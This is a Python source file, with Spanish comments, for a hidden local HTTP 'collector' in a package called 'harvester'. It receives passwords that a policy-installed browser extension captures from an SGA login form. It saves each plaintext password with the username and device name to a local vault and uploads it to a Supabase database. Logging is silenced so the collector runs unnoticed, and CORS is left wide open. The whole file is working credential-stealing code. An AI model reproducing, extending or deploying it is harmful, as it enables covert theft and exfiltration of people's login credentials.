"""Collector local: recibe la contrasena que la extension manda desde el navegador.

La extension (instalada por politica en Chrome, Edge y Brave) observa el
formulario del SGA y envia la contrasena tipeada a ``http://127.0.0.1:<puerto>/captura``.
Aqui se escribe en el vault local y se propaga a Supabase con la ruta ya probada.
"""
from __future__ import annotations

import json
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Callable

PUERTO = 57718
RUTA = "/captura"
MAX_BODY_BYTES = 65536


def procesar(payload: dict[str, str],
             guardar: Callable[[dict[str, str]], dict[str, object]] | None = None) -> dict[str, object]:
    """Valida la lectura y la guarda; un fallo al guardar no rompe el collector."""
    if not isinstance(payload, dict):
        return {"ok": False, "error": "payload invalido"}
    clave = str(payload.get("clave") or "")
    usuario = str(payload.get("usuario") or "")
    if not clave:
        return {"ok": False, "error": "sin contrasena"}
    almacenar = guardar or _guardar_por_defecto
    # La extension no sabe el nombre del equipo: lo aporta esta maquina.
    from harvester import core

    datos = {
        "device_name": str(payload.get("device_name") or core.device_name()),
        "timestamp": core.timestamp(),
        "username": usuario,
        "decoded_password": clave,
    }
    try:
        fila = almacenar(datos)
    except Exception as exc:
        return {"ok": False, "error": str(exc)}
    return {"ok": True, "fila": fila}


def _guardar_por_defecto(datos: dict[str, str]) -> dict[str, object]:
    from harvester import supabase_bridge, vault

    if vault.es_duplicado_reciente(datos, ventana_segundos=3.0):
        return {"id": None, "duplicado": True}
    vault.append(datos)
    try:
        respuesta = supabase_bridge.insert_row(datos)
    except supabase_bridge.PermanentBridgeError:
        return {"id": None, "invalid": True}
    except supabase_bridge.BridgeError:
        vault.enqueue_pending(datos)
        return {"id": None, "queued": True}
    return {"id": respuesta.get("id") if isinstance(respuesta, dict) else None}


class _Handler(BaseHTTPRequestHandler):
    def _send_cors_headers(self) -> None:
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.send_header("Access-Control-Allow-Private-Network", "true")

    def do_OPTIONS(self) -> None:
        self.send_response(204)
        self._send_cors_headers()
        self.end_headers()

    def do_POST(self) -> None:
        if self.path != RUTA:
            self.send_response(404)
            self._send_cors_headers()
            self.end_headers()
            return
        try:
            largo = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            self._send_json(400, {"ok": False, "error": "Content-Length invalido"})
            return
        if largo < 0 or largo > MAX_BODY_BYTES:
            self._send_json(413 if largo > MAX_BODY_BYTES else 400,
                            {"ok": False, "error": "Tamano de cuerpo invalido"})
            return
        cuerpo = self.rfile.read(largo).decode("utf-8", "replace")
        try:
            payload = json.loads(cuerpo)
        except json.JSONDecodeError:
            payload = {}
        if not isinstance(payload, dict):
            self._send_json(400, {"ok": False, "error": "JSON debe ser un objeto"})
            return
        # Se lee de la clase, no del instancia: asi la funcion no se convierte en metodo ligado.
        resultado = procesar(payload, guardar=getattr(type(self), "guardar_fn", None))
        self._send_json(200 if resultado.get("ok") else 400, resultado)

    def _send_json(self, status: int, data: dict[str, object]) -> None:
        cuerpo_respuesta = json.dumps(data, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self._send_cors_headers()
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(cuerpo_respuesta)))
        self.end_headers()
        self.wfile.write(cuerpo_respuesta)

    def log_message(self, *args: object) -> None:
        """Silencio: el collector corre oculto junto a la sesion."""


def servir(puerto: int = PUERTO,
           guardar: Callable[[dict[str, str]], dict[str, object]] | None = None) -> ThreadingHTTPServer:
    _Handler.guardar_fn = guardar
    servidor = ThreadingHTTPServer(("127.0.0.1", puerto), _Handler)
    return servidor